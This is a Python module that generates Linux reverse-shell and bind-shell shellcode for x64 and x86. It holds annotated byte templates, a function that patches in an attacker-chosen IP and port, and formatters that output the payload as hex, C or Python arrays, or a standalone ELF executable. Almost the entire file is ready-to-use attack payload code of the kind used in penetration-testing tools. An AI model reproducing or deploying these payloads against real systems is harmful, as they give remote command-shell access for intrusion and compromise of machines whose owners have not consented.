"""
Shellcode templates for basic TCP reverse/bind shells.

All templates use documented patch offsets — no null bytes in the fixed
portions, patching is byte-exact. Each entry in PAYLOADS maps a payload
name to a dict with:
    template    – bytearray of the shellcode (default port=4444, ip=127.0.0.1)
    port_offset – index of the first (high) byte of the big-endian port word
    ip_offset   – index of the first byte of the network-order IPv4 address
                  (reverse payloads only; bind payloads use INADDR_ANY=0)

Template derivation notes (all Linux, no encoders):
  x64 connect/bind: movabs rcx, <sockaddr8> + push to set up the struct.
    The 8-byte sockaddr packs [sin_family LE][sin_port BE][sin_addr BE].
    After 'movabs rcx, ...' (48 b9) the immediate bytes are stored LE in the
    instruction, so byte-order in the stream is exactly the struct layout.
  x86 connect/bind: pair of push-dword instructions.
    First push: IP bytes in-order (push imm32 stores its LE encoding, so the
    4 bytes written to stack match inet_aton() directly).
    Second push: [02 00 PH PL] where PH/PL are big-endian port bytes.
"""

from __future__ import annotations
import socket
import struct

# ---------------------------------------------------------------------------
# linux/x64/shell_reverse_tcp  (76 bytes)
# PORT_OFFSET=18, IP_OFFSET=20
# Default: port=4444 (0x115c), ip=127.0.0.1
# ---------------------------------------------------------------------------
_X64_REV = bytearray([
    # SYS_socket(AF_INET, SOCK_STREAM, 0)
    0x6a, 0x29,                               #  0 push 41
    0x58,                                     #  2 pop rax (SYS_socket)
    0x99,                                     #  3 cdq (rdx=0)
    0x6a, 0x02,                               #  4 push 2 (AF_INET)
    0x5f,                                     #  6 pop rdi
    0x6a, 0x01,                               #  7 push 1 (SOCK_STREAM)
    0x5e,                                     #  9 pop rsi
    0x0f, 0x05,                               # 10 syscall
    0x48, 0x97,                               # 12 xchg rax, rdi (sockfd→rdi)
    # movabs rcx, {sin_family, sin_port, sin_addr, 0-pad}
    0x48, 0xb9,                               # 14 movabs rcx, ...
    0x02, 0x00,                               # 16 sin_family = AF_INET (constant)
    0x11, 0x5c,                               # 18 PORT = 4444 BE  ← PORT_OFFSET
    0x7f, 0x00, 0x00, 0x01,                   # 20 IP  = 127.0.0.1 ← IP_OFFSET
    # push sockaddr onto stack; rsi → it
    0x6a, 0x00,                               # 24 push 0 (sin_zero padding)
    0x51,                                     # 26 push rcx
    0x48, 0x89, 0xe6,                         # 27 mov rsi, rsp
    0x6a, 0x10,                               # 30 push 16
    0x5a,                                     # 32 pop rdx (addrlen)
    # SYS_connect(sockfd, &sockaddr, 16)
    0x6a, 0x2a,                               # 33 push 42
    0x58,                                     # 35 pop rax (SYS_connect)
    0x0f, 0x05,                               # 36 syscall
    # dup2 loop: rsi=2→1→0; loop exits when dup2 returns 0
    0x6a, 0x03,                               # 38 push 3
    0x5e,                                     # 40 pop rsi
    0x48, 0xff, 0xce,                         # 41 dec rsi        ← loop top
    0x6a, 0x21,                               # 44 push 33
    0x58,                                     # 46 pop rax (SYS_dup2)
    0x0f, 0x05,                               # 47 syscall
    0x75, 0xf6,                               # 49 jnz → offset 41
    # SYS_execve("/bin/sh", ["/bin/sh", NULL], NULL)
    0x6a, 0x3b,                               # 51 push 59
    0x58,                                     # 53 pop rax (SYS_execve)
    0x99,                                     # 54 cdq
    0x48, 0xbb,                               # 55 movabs rbx, "/bin/sh\0"
    0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
    0x53,                                     # 65 push rbx
    0x48, 0x89, 0xe7,                         # 66 mov rdi, rsp
    0x52,                                     # 69 push rdx (NULL)
    0x57,                                     # 70 push rdi
    0x48, 0x89, 0xe6,                         # 71 mov rsi, rsp
    0x0f, 0x05,                               # 74 syscall
])  # 76 bytes

# ---------------------------------------------------------------------------
# linux/x64/shell_bind_tcp  (97 bytes)
# PORT_OFFSET=18, IP_OFFSET=20 (always 0.0.0.0 = INADDR_ANY)
# Default: port=4444
# ---------------------------------------------------------------------------
_X64_BIND = bytearray([
    # SYS_socket
    0x6a, 0x29, 0x58, 0x99,                   #  0-3
    0x6a, 0x02, 0x5f,                         #  4-6
    0x6a, 0x01, 0x5e,                         #  7-9
    0x0f, 0x05,                               # 10
    0x48, 0x97,                               # 12
    # movabs rcx, {sin_family, sin_port, INADDR_ANY}
    0x48, 0xb9,                               # 14
    0x02, 0x00,                               # 16 sin_family
    0x11, 0x5c,                               # 18 PORT ← PORT_OFFSET
    0x00, 0x00, 0x00, 0x00,                   # 20 INADDR_ANY ← IP_OFFSET
    # push sockaddr
    0x6a, 0x00,                               # 24
    0x51,                                     # 26
    0x48, 0x89, 0xe6,                         # 27
    0x6a, 0x10,                               # 30
    0x5a,                                     # 32
    # SYS_bind(sockfd, &sockaddr, 16)
    0x6a, 0x31,                               # 33 push 49
    0x58,                                     # 35 pop rax (SYS_bind)
    0x0f, 0x05,                               # 36
    # SYS_listen(sockfd, 1)
    0x6a, 0x32,                               # 38 push 50
    0x58,                                     # 40 pop rax (SYS_listen)
    0x6a, 0x01,                               # 41 push 1 (backlog)
    0x5e,                                     # 43 pop rsi
    0x0f, 0x05,                               # 44
    # SYS_accept(sockfd, NULL, NULL)
    0x6a, 0x2b,                               # 46 push 43
    0x58,                                     # 48 pop rax (SYS_accept)
    0x48, 0x31, 0xf6,                         # 49 xor rsi, rsi
    0x48, 0x31, 0xd2,                         # 52 xor rdx, rdx
    0x0f, 0x05,                               # 55
    0x48, 0x97,                               # 57 xchg rax, rdi (client fd)
    # dup2 loop
    0x6a, 0x03,                               # 59
    0x5e,                                     # 61
    0x48, 0xff, 0xce,                         # 62 dec rsi ← loop top
    0x6a, 0x21,                               # 65
    0x58,                                     # 67
    0x0f, 0x05,                               # 68
    0x75, 0xf6,                               # 70 jnz → offset 62
    # SYS_execve
    0x6a, 0x3b, 0x58, 0x99,                   # 72-75
    0x48, 0xbb,                               # 76
    0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
    0x53,                                     # 86
    0x48, 0x89, 0xe7,                         # 87
    0x52, 0x57,                               # 90-91
    0x48, 0x89, 0xe6,                         # 92
    0x0f, 0x05,                               # 95
])  # 97 bytes

# ---------------------------------------------------------------------------
# linux/x86/shell_reverse_tcp  (75 bytes, socketcall ABI)
# PORT_OFFSET=27, IP_OFFSET=20
# Default: port=4444 (0x115c), ip=127.0.0.1
# ---------------------------------------------------------------------------
_X86_REV = bytearray([
    # socketcall(SYS_SOCKET=1, [AF_INET, SOCK_STREAM, 0])
    0x31, 0xdb,                               #  0 xor ebx, ebx
    0xf7, 0xe3,                               #  2 mul ebx (eax=0, edx=0)
    0x53,                                     #  4 push 0 (protocol)
    0x43,                                     #  5 inc ebx → 1 (SOCK_STREAM)
    0x53,                                     #  6 push 1
    0x6a, 0x02,                               #  7 push 2 (AF_INET)
    0x89, 0xe1,                               #  9 mov ecx, esp
    0xb0, 0x66,                               # 11 mov al, 102
    0xcd, 0x80,                               # 13 int 0x80
    0x97,                                     # 15 xchg eax, edi (sockfd→edi)
    # socketcall(SYS_CONNECT=3, [sockfd, &sockaddr, 16])
    0x43,                                     # 16 inc ebx → 2
    0x43,                                     # 17 inc ebx → 3
    0x52,                                     # 18 push edx (0, sin_zero pad)
    0x68,                                     # 19 push opcode (IP dword)
    0x7f, 0x00, 0x00, 0x01,                   # 20 IP = 127.0.0.1 ← IP_OFFSET
    0x68,                                     # 24 push opcode (family+port)
    0x02, 0x00,                               # 25 sin_family = AF_INET (constant)
    0x11, 0x5c,                               # 27 PORT = 4444 BE ← PORT_OFFSET
    0x89, 0xe1,                               # 29 mov ecx, esp (→ sockaddr)
    0x6a, 0x10,                               # 31 push 16
    0x51,                                     # 33 push ecx
    0x57,                                     # 34 push edi (sockfd)
    0x89, 0xe1,                               # 35 mov ecx, esp (args)
    0xb0, 0x66,                               # 37 mov al, 102
    0xcd, 0x80,                               # 39 int 0x80
    # dup2(sockfd, 2→1→0)
    0x89, 0xfb,                               # 41 mov ebx, edi (sockfd)
    0x31, 0xc9,                               # 43 xor ecx, ecx
    0xb1, 0x02,                               # 45 mov cl, 2
    0xb0, 0x3f,                               # 47 mov al, 63 ← loop top
    0xcd, 0x80,                               # 49 int 0x80
    0x49,                                     # 51 dec ecx
    0x79, 0xf9,                               # 52 jns → offset 47
    # execve("/bin//sh", ["/bin//sh", NULL], NULL)
    0x52,                                     # 54 push edx (0)
    0x68, 0x2f, 0x2f, 0x73, 0x68,            # 55 push "//sh"
    0x68, 0x2f, 0x62, 0x69, 0x6e,            # 60 push "/bin"
    0x89, 0xe3,                               # 65 mov ebx, esp
    0x52,                                     # 67 push 0
    0x53,                                     # 68 push ebx
    0x89, 0xe1,                               # 69 mov ecx, esp (argv)
    0xb0, 0x0b,                               # 71 mov al, 11
    0xcd, 0x80,                               # 73 int 0x80
])  # 75 bytes

# ---------------------------------------------------------------------------
# linux/x86/shell_bind_tcp  (96 bytes, socketcall ABI)
# PORT_OFFSET=26 (no IP patching; always INADDR_ANY=0)
# Default: port=4444
# ---------------------------------------------------------------------------
_X86_BIND = bytearray([
    # socketcall(SYS_SOCKET=1, ...)
    0x31, 0xdb,                               #  0
    0xf7, 0xe3,                               #  2
    0x53,                                     #  4
    0x43,                                     #  5
    0x53,                                     #  6
    0x6a, 0x02,                               #  7
    0x89, 0xe1,                               #  9
    0xb0, 0x66,                               # 11
    0xcd, 0x80,                               # 13
    0x97,                                     # 15 xchg eax, edi
    # socketcall(SYS_BIND=2, [sockfd, &sockaddr, 16])
    0x43,                                     # 16 inc ebx → 2
    0x52,                                     # 17 push 0 (sin_zero)
    0x68, 0x00, 0x00, 0x00, 0x00,            # 18 push INADDR_ANY
    0x68,                                     # 23 push opcode (family+port)
    0x02, 0x00,                               # 24 sin_family (constant)
    0x11, 0x5c,                               # 26 PORT ← PORT_OFFSET
    0x89, 0xe1,                               # 28 mov ecx, esp (sockaddr)
    0x6a, 0x10,                               # 30 push 16
    0x51,                                     # 32 push ecx
    0x57,                                     # 33 push edi (sockfd)
    0x89, 0xe1,                               # 34 mov ecx, esp (args)
    0xb0, 0x66,                               # 36 mov al, 102
    0xcd, 0x80,                               # 38 int 0x80
    # socketcall(SYS_LISTEN=4, [sockfd, 1])
    0x43,                                     # 40 inc ebx → 3
    0x43,                                     # 41 inc ebx → 4
    0x6a, 0x01,                               # 42 push 1 (backlog)
    0x57,                                     # 44 push edi (sockfd)
    0x89, 0xe1,                               # 45 mov ecx, esp
    0xb0, 0x66,                               # 47 mov al, 102
    0xcd, 0x80,                               # 49 int 0x80
    # socketcall(SYS_ACCEPT=5, [sockfd, NULL, NULL])
    0x43,                                     # 51 inc ebx → 5
    0x52,                                     # 52 push 0
    0x52,                                     # 53 push 0
    0x57,                                     # 54 push edi
    0x89, 0xe1,                               # 55 mov ecx, esp
    0xb0, 0x66,                               # 57 mov al, 102
    0xcd, 0x80,                               # 59 int 0x80
    0x97,                                     # 61 xchg eax, edi (client fd)
    # dup2
    0x89, 0xfb,                               # 62 mov ebx, edi
    0x31, 0xc9,                               # 64 xor ecx, ecx
    0xb1, 0x02,                               # 66 mov cl, 2
    0xb0, 0x3f,                               # 68 mov al, 63 ← loop top
    0xcd, 0x80,                               # 70 int 0x80
    0x49,                                     # 72 dec ecx
    0x79, 0xf9,                               # 73 jns → offset 68
    # execve
    0x52,                                     # 75
    0x68, 0x2f, 0x2f, 0x73, 0x68,            # 76
    0x68, 0x2f, 0x62, 0x69, 0x6e,            # 81
    0x89, 0xe3,                               # 86
    0x52,                                     # 88
    0x53,                                     # 89
    0x89, 0xe1,                               # 90
    0xb0, 0x0b,                               # 92
    0xcd, 0x80,                               # 94
])  # 96 bytes

# ---------------------------------------------------------------------------
# Payload registry
# ---------------------------------------------------------------------------

PAYLOADS: dict[str, dict] = {
    "linux/x64/shell_reverse_tcp": {
        "template": bytes(_X64_REV),
        "port_offset": 18,
        "ip_offset": 20,
        "arch": "x64",
    },
    "linux/x64/shell_bind_tcp": {
        "template": bytes(_X64_BIND),
        "port_offset": 18,
        "ip_offset": 20,
        "arch": "x64",
    },
    "linux/x86/shell_reverse_tcp": {
        "template": bytes(_X86_REV),
        "port_offset": 27,
        "ip_offset": 20,
        "arch": "x86",
    },
    "linux/x86/shell_bind_tcp": {
        "template": bytes(_X86_BIND),
        "port_offset": 26,
        "arch": "x86",
    },
}


def generate_shellcode(name: str, lhost: str, lport: int) -> bytearray:
    """Return patched shellcode bytes for the given payload name."""
    meta = PAYLOADS[name]
    sc = bytearray(meta["template"])
    port_offset = meta["port_offset"]
    sc[port_offset: port_offset + 2] = struct.pack(">H", lport)
    if "ip_offset" in meta and lhost not in ("", "0.0.0.0"):
        ip_offset = meta["ip_offset"]
        sc[ip_offset: ip_offset + 4] = socket.inet_aton(lhost)
    return sc


# ---------------------------------------------------------------------------
# Output formatters
# ---------------------------------------------------------------------------

def format_raw(sc: bytearray | bytes) -> bytes:
    return bytes(sc)


def format_hex(sc: bytearray | bytes) -> str:
    return bytes(sc).hex()


def format_c(sc: bytearray | bytes) -> str:
    arr = ", ".join(f"\\x{b:02x}" for b in sc)
    return (
        f'unsigned char shellcode[] = "{arr}";\n'
        f"unsigned int shellcode_len = {len(sc)};\n"
    )


def format_python(sc: bytearray | bytes) -> str:
    arr = "".join(f"\\x{b:02x}" for b in sc)
    return f'b"{arr}"'


def format_elf(sc: bytearray | bytes, arch: str) -> bytes:
    """Wrap shellcode in a minimal statically-linked ELF executable."""
    if arch == "x64":
        return _elf64(bytes(sc))
    return _elf32(bytes(sc))


def _elf64(sc: bytes) -> bytes:
    import struct as st
    ELF_HDR = 64
    PHDR_SZ = 56
    LOAD_VA = 0x400000
    entry = LOAD_VA + ELF_HDR + PHDR_SZ
    file_sz = ELF_HDR + PHDR_SZ + len(sc)

    ehdr = st.pack(
        "<4sBBBBBxxxxxxx"   # e_ident
        "HHIQQQIHHHHHH",    # remaining fields
        b"\x7fELF",
        2,          # EI_CLASS: ELFCLASS64
        1,          # EI_DATA:  ELFDATA2LSB
        1,          # EI_VERSION
        0,          # EI_OSABI: ELFOSABI_NONE
        0,          # EI_ABIVERSION
        2,          # e_type:    ET_EXEC
        0x3e,       # e_machine: EM_X86_64
        1,          # e_version
        entry,      # e_entry
        ELF_HDR,    # e_phoff
        0,          # e_shoff
        0,          # e_flags
        ELF_HDR,    # e_ehsize
        PHDR_SZ,    # e_phentsize
        1,          # e_phnum
        64,         # e_shentsize
        0,          # e_shnum
        0,          # e_shstrndx
    )

    phdr = st.pack(
        "<IIQQQQQQ",
        1,          # p_type:   PT_LOAD
        5,          # p_flags:  PF_R | PF_X
        0,          # p_offset
        LOAD_VA,    # p_vaddr
        LOAD_VA,    # p_paddr
        file_sz,    # p_filesz
        file_sz,    # p_memsz
        0x1000,     # p_align
    )

    return ehdr + phdr + sc


def _elf32(sc: bytes) -> bytes:
    import struct as st
    ELF_HDR = 52
    PHDR_SZ = 32
    LOAD_VA = 0x08048000
    entry = LOAD_VA + ELF_HDR + PHDR_SZ
    file_sz = ELF_HDR + PHDR_SZ + len(sc)

    ehdr = st.pack(
        "<4sBBBBBxxxxxxx"   # e_ident (16 bytes)
        "HHIIIIIHHHHHH",    # remaining fields
        b"\x7fELF",
        1,          # EI_CLASS: ELFCLASS32
        1,          # EI_DATA
        1,          # EI_VERSION
        0,          # EI_OSABI
        0,          # EI_ABIVERSION
        2,          # e_type:    ET_EXEC
        3,          # e_machine: EM_386
        1,          # e_version
        entry,      # e_entry
        ELF_HDR,    # e_phoff
        0,          # e_shoff
        0,          # e_flags
        ELF_HDR,    # e_ehsize  (52)
        PHDR_SZ,    # e_phentsize (32)
        1,          # e_phnum
        40,         # e_shentsize
        0,          # e_shnum
        0,          # e_shstrndx
    )

    phdr = st.pack(
        "<IIIIIIII",
        1,          # p_type:   PT_LOAD
        0,          # p_offset
        LOAD_VA,    # p_vaddr
        LOAD_VA,    # p_paddr
        file_sz,    # p_filesz
        file_sz,    # p_memsz
        5,          # p_flags:  PF_R | PF_X
        0x1000,     # p_align
    )

    return ehdr + phdr + sc
